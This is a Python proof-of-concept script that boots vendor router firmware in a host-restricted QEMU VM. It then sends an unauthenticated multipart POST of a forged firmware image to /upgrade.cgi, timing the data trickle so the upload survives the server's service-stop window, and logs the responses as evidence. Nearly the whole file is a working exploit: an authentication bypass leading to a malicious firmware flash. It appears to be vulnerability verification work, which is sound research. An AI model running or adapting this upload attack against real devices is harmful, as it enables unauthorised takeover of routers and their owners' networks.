#!/usr/bin/env python3
"""B08-22 PoC, Level 1 (full-system QEMU), step 2: boot the vendor firmware and send the unauthenticated upload.

usage: run_l1.py <work_dir> <out_dir> [attack_image]        (after build_l1.sh <work_dir>)

Boots ONE VM: <work>/l1/initramfs.cpio.gz on the Debian 4.19 Malta kernel, guest 192.168.60.1:80 forwarded to
127.0.0.1:<free port> (restrict=on: nothing leaves the host).  When the guest reports that the vendor boot has started
httpd, it sends - with plain sockets, no credentials at all:
  1. GET  /log.cgi        control: a handler that has the authentication hook (mime_handlers entry +0x14 = 0x4114a4)
                           -> the login page although the default password was changed
  2. POST /upgrade.cgi    multipart field "binfile" = forged update file, NO Cookie header
  4. GET  /               afterwards (device still alive?)
and keeps the raw responses.  The VM is terminated when the guest has printed its evidence (or after --max-wait).
Output in <out_dir>: qemu_cmd.txt, console.log (verbatim serial console), NN_*.resp (raw HTTP responses),
NN_*.req (request head), result.json.
"""
import argparse, datetime, json, os, shlex, socket, subprocess, sys, threading, time
from pathlib import Path

BOUNDARY = "----B08PoCBoundary7f3a1c9e"
KERNEL = Path.home() / "datasets/kernels/vmlinux-4.19.0-21-4kc-malta"


def multipart(path):
    """multipart/form-data body with one file field "binfile" -> (request head + part header, file data, closing part)"""
    head = ('--%s\r\nContent-Disposition: form-data; name="binfile"; filename="%s"\r\n'
            'Content-Type: application/octet-stream\r\n\r\n' % (BOUNDARY, os.path.basename(path))).encode()
    return head, Path(path).read_bytes(), ("\r\n--%s--\r\n" % BOUNDARY).encode()


def http(port, method, target, body=None, timeout=400.0, body_delay=0.0):
    """send the request with plain sockets.  body_delay > 0: the head + the multipart part header go first and the
    file data in 256-byte pieces spread over `body_delay` seconds: httpd runs /sbin/stop_services.sh (several seconds
    under TCG) before it waits for upload data with waitfor(fileno(stream), 30) in do_upgrade, so data has to keep
    arriving during that window (a real multi-MB firmware upload always has data pending)."""
    hdrs = "%s %s HTTP/1.1\r\nHost: 192.168.60.1\r\nUser-Agent: b08-22-poc\r\nConnection: close\r\n" % (method, target)
    if body is not None:
        hdrs += "Content-Length: %d\r\nContent-Type: multipart/form-data; boundary=%s\r\n" % (sum(map(len, body)), BOUNDARY)
    req = (hdrs + "\r\n").encode()
    t0 = time.time()
    s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    s.settimeout(timeout)
    if body is None:
        s.sendall(req)
    else:
        # head + multipart part header first; the file data is trickled in 256-byte pieces over `body_delay` seconds
        s.sendall(req + body[0])
        data, n = body[1], max(1, (len(body[1]) + 255) // 256)
        for i in range(0, len(data), 256):
            time.sleep(body_delay / n)
            s.sendall(data[i:i + 256])
        s.sendall(body[2])
        req += body[0] + body[1] + body[2]
    chunks = []
    while True:
        b = s.recv(65536)
        if not b:
            break
        chunks.append(b)
    s.close()
    return req, b"".join(chunks), time.time() - t0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("work")
    ap.add_argument("out")
    ap.add_argument("image", nargs="?", default=None)
    ap.add_argument("--max-wait", type=int, default=540, help="seconds to wait for the guest evidence after the POST")
    a = ap.parse_args()
    work, out = Path(a.work).resolve(), Path(a.out).resolve()
    out.mkdir(parents=True, exist_ok=True)
    image = Path(a.image or work / "l1/lab/fw_attack.bin")   # the small forged image (attack_s)
    console = out / "console.log"
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    cmd = ["qemu-system-mipsel", "-M", "malta", "-cpu", "24Kf", "-m", "256", "-display", "none", "-monitor", "none",
           "-no-reboot", "-kernel", str(KERNEL), "-initrd", str(work / "l1/initramfs.cpio.gz"),
           "-append", "console=ttyS0,115200 rdinit=/init loglevel=4 panic=0",
           "-nic", "user,model=pcnet,restrict=on,net=192.168.60.0/24,host=192.168.60.2,hostfwd=tcp:127.0.0.1:%d-192.168.60.1:80" % port,
           "-serial", "file:" + str(console), "-serial", "none", "-pidfile", str(out / "qemu.pid")]
    (out / "qemu_cmd.txt").write_text(shlex.join(cmd) + "\n")
    meta = {"started": datetime.datetime.now().astimezone().isoformat(timespec="seconds"), "vm_cmd": shlex.join(cmd),
            "port": port, "guest": "192.168.60.1:80", "image": str(image), "image_bytes": image.stat().st_size, "probes": []}
    print(datetime.datetime.now().astimezone().isoformat(timespec="seconds"), meta["vm_cmd"], flush=True)

    def probe(n, label, method, target, body=None, timeout=400.0, body_delay=0.0):
        rec = {"n": n, "label": label, "method": method, "target": target, "cookie": "none",
               "body_bytes": sum(map(len, body)) if body is not None else 0, "file_data_trickled_over_s": body_delay or None}
        try:
            req, resp, dt = http(port, method, target, body, timeout, body_delay)
            head, _, resp_body = resp.partition(b"\r\n\r\n")
            lines = head.decode("latin1").split("\r\n")
            rec.update(status=lines[0], response_bytes=len(resp), seconds=round(dt, 1),
                       server=[l.split(": ", 1)[1] for l in lines[1:] if l.lower().startswith("server:")],
                       title=(resp_body.split(b"<title>")[1].split(b"</title>")[0].decode("latin1", "replace")
                              if b"<title>" in resp_body else None),
                       has_login_form=(b"login_passwd" in resp_body), has_upgrade_form=(b'name="binfile"' in resp_body),
                       has_success=(b"success" in resp_body.lower()))
            (out / ("%02d_%s.resp" % (n, label))).write_bytes(resp)
            (out / ("%02d_%s.req" % (n, label))).write_bytes(req if body is None else req.split(b"\r\n\r\n", 1)[0] + b"\r\n\r\n" + body[0])
        except (OSError, socket.timeout) as exc:
            rec.update(error="%s: %s" % (type(exc).__name__, exc))
        meta["probes"].append(rec)
        print(json.dumps(rec), flush=True)

    results = {}
    with console.open("wb", buffering=0) as log, (out / "qemu.stderr").open("wb") as err:
        vm = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=log, stderr=err)
        meta["pid"] = vm.pid

        def post_thread():
            # 2. the PoC: one multipart POST to /upgrade.cgi without any cookie or credential
            probe(2, "POST_upgrade.cgi_NO_COOKIE", "POST", "/upgrade.cgi", multipart(image), body_delay=25.0)
            time.sleep(2)
            # 4. is the device still alive?
            probe(4, "GET_after", "GET", "/", None, timeout=30.0)

        try:
            t0 = time.monotonic()
            stage = "boot"
            th = None
            while vm.poll() is None:
                data = console.read_bytes()
                if stage == "boot" and b"=== PROBE NOW ===" in data:
                    stage = "attack"
                    meta["boot_s"] = round(time.monotonic() - t0, 1)
                    # 1. control: a handler whose table entry HAS the authentication hook (log.cgi*: 0x4114a4)
                    probe(1, "GET_log.cgi_NO_COOKIE", "GET", "/log.cgi", None, timeout=30.0)
                    th = threading.Thread(target=post_thread, daemon=True)
                    th.start()
                    deadline = time.monotonic() + a.max_wait
                elif stage == "attack" and b"=== FLASH EVIDENCE END ===" in data:
                    stage = "done"
                    break
                if stage == "attack" and time.monotonic() > deadline:
                    meta["timeout"] = "guest evidence not complete"
                    break
                if stage == "boot" and time.monotonic() > t0 + 240:
                    meta["timeout"] = "guest never reported httpd"
                    break
                time.sleep(0.5)
            if th is not None and th.is_alive():
                th.join(timeout=420)
        finally:
            meta["ended"] = datetime.datetime.now().astimezone().isoformat(timespec="seconds")
            if vm.poll() is None:
                vm.terminate()
                try:
                    vm.wait(timeout=10)
                except subprocess.TimeoutExpired:
                    vm.kill(); vm.wait()
            meta["qemu_exit"] = vm.returncode
            (out / "result.json").write_text(json.dumps(meta, indent=2) + "\n")
    print(json.dumps({k: meta.get(k) for k in ("boot_s", "qemu_exit", "timeout", "ended")}), flush=True)


if __name__ == "__main__":
    main()
